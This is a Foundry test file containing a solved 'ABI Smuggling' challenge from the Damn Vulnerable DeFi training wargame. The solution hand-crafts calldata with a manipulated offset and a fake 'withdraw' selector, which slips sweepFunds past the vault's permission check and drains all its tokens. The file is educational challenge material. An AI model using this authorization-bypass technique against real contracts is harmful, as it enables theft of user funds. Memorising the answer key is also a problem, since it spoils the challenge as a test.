// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {SelfAuthorizedVault, AuthorizedExecutor, IERC20} from "../../src/abi-smuggling/SelfAuthorizedVault.sol";

contract ABISmugglingChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant VAULT_TOKEN_BALANCE = 1_000_000e18;

    DamnValuableToken token;
    SelfAuthorizedVault vault;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Deploy token
        token = new DamnValuableToken();

        // Deploy vault
        vault = new SelfAuthorizedVault();

        // Set permissions in the vault
        //	sweepFunds(address,address)
        bytes32 deployerPermission = vault.getActionId(hex"85fb709d", deployer, address(vault));
        //withdraw(address,address,uint256)
        bytes32 playerPermission = vault.getActionId(hex"d9caed12", player, address(vault));
        bytes32[] memory permissions = new bytes32[](2);
        permissions[0] = deployerPermission;
        permissions[1] = playerPermission;
        vault.setPermissions(permissions);

        // Fund the vault with tokens
        token.transfer(address(vault), VAULT_TOKEN_BALANCE);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        // Vault is initialized
        assertGt(vault.getLastWithdrawalTimestamp(), 0);
        assertTrue(vault.initialized());

        // Token balances are correct
        assertEq(token.balanceOf(address(vault)), VAULT_TOKEN_BALANCE);
        assertEq(token.balanceOf(player), 0);

        // Cannot call Vault directly
        vm.expectRevert(SelfAuthorizedVault.CallerNotAllowed.selector);
        vault.sweepFunds(deployer, IERC20(address(token)));
        vm.prank(player);
        vm.expectRevert(SelfAuthorizedVault.CallerNotAllowed.selector);
        vault.withdraw(address(token), player, 1e18);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_abiSmuggling() public checkSolvedByPlayer {
        // --- START OF RAW CALLDATA LAYOUT ---

        // [0-3]     Function Selector for execute(address,bytes)
        // [4-35]    Target Address (vault)
        // [36-67]   Manipulated Offset: Points to byte 132 (4 + 128).
        //           This tells Solidity to skip the "fake" data area.

        // [68-99]   The Ignored Slot: In standard ABI, this is where the length should be.
        //           However, the execution engine skips this because of our manipulated offset.

        // [100-103] Fake ActionData Selector (withdraw):
        //           The Assembly "gatekeeper" reads calldataload(100) and sees this.
        //           It passes the permission check because 'withdraw' is allowed.

        // [104-131] Padding for Alignment: Ensures our "real" payload starts at a 32-byte
        //           word boundary (byte 132) for a clean, valid ABI structure.

        // [132-163] Real ActionData Length: Solidity jumps here (offset 128) to start
        //           decoding the actionData. It reads the true length of our malicious payload.
        //           length = 4+32+32 = 68

        // [164-167] Real Malicious Selector (sweepFunds/redeem):
        //           This is the "smuggled" function that actually executes.

        // [168-199] Parameter 1: Receiver Address
        // [200-231] Parameter 2: Token Address

        // --- END OF RAW CALLDATA LAYOUT ---

        bytes memory payload = abi.encodePacked(
            // 1. Selector for execute(address,bytes)
            AuthorizedExecutor.execute.selector,
            // 2. Target Address (vault)
            uint256(uint160(address(vault))),
            // 3. Manipulated Offset 128
            uint256(128),
            // 4. Ignored Slot
            uint256(0),
            // 5. Fake ActionData Selector (withdraw)
            SelfAuthorizedVault.withdraw.selector,
            // 6. Padding for Alignment, to make 32 bytes
            new bytes(28),
            // 7. Real ActionData Length, 4+32+32
            uint256(68),
            // 8. malicious Selector (sweepFunds)
            SelfAuthorizedVault.sweepFunds.selector,
            // 9. Parameter 1: Receiver Address
            uint256(uint160(recovery)),
            // 10. Parameter 2: Token Address
            uint256(uint160(address(token)))
        );

        (bool success,) = address(vault).call{value: 0}(payload);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // All tokens taken from the vault and deposited into the designated recovery account
        assertEq(token.balanceOf(address(vault)), 0, "Vault still has tokens");
        assertEq(token.balanceOf(recovery), VAULT_TOKEN_BALANCE, "Not enough tokens in recovery account");
    }
}
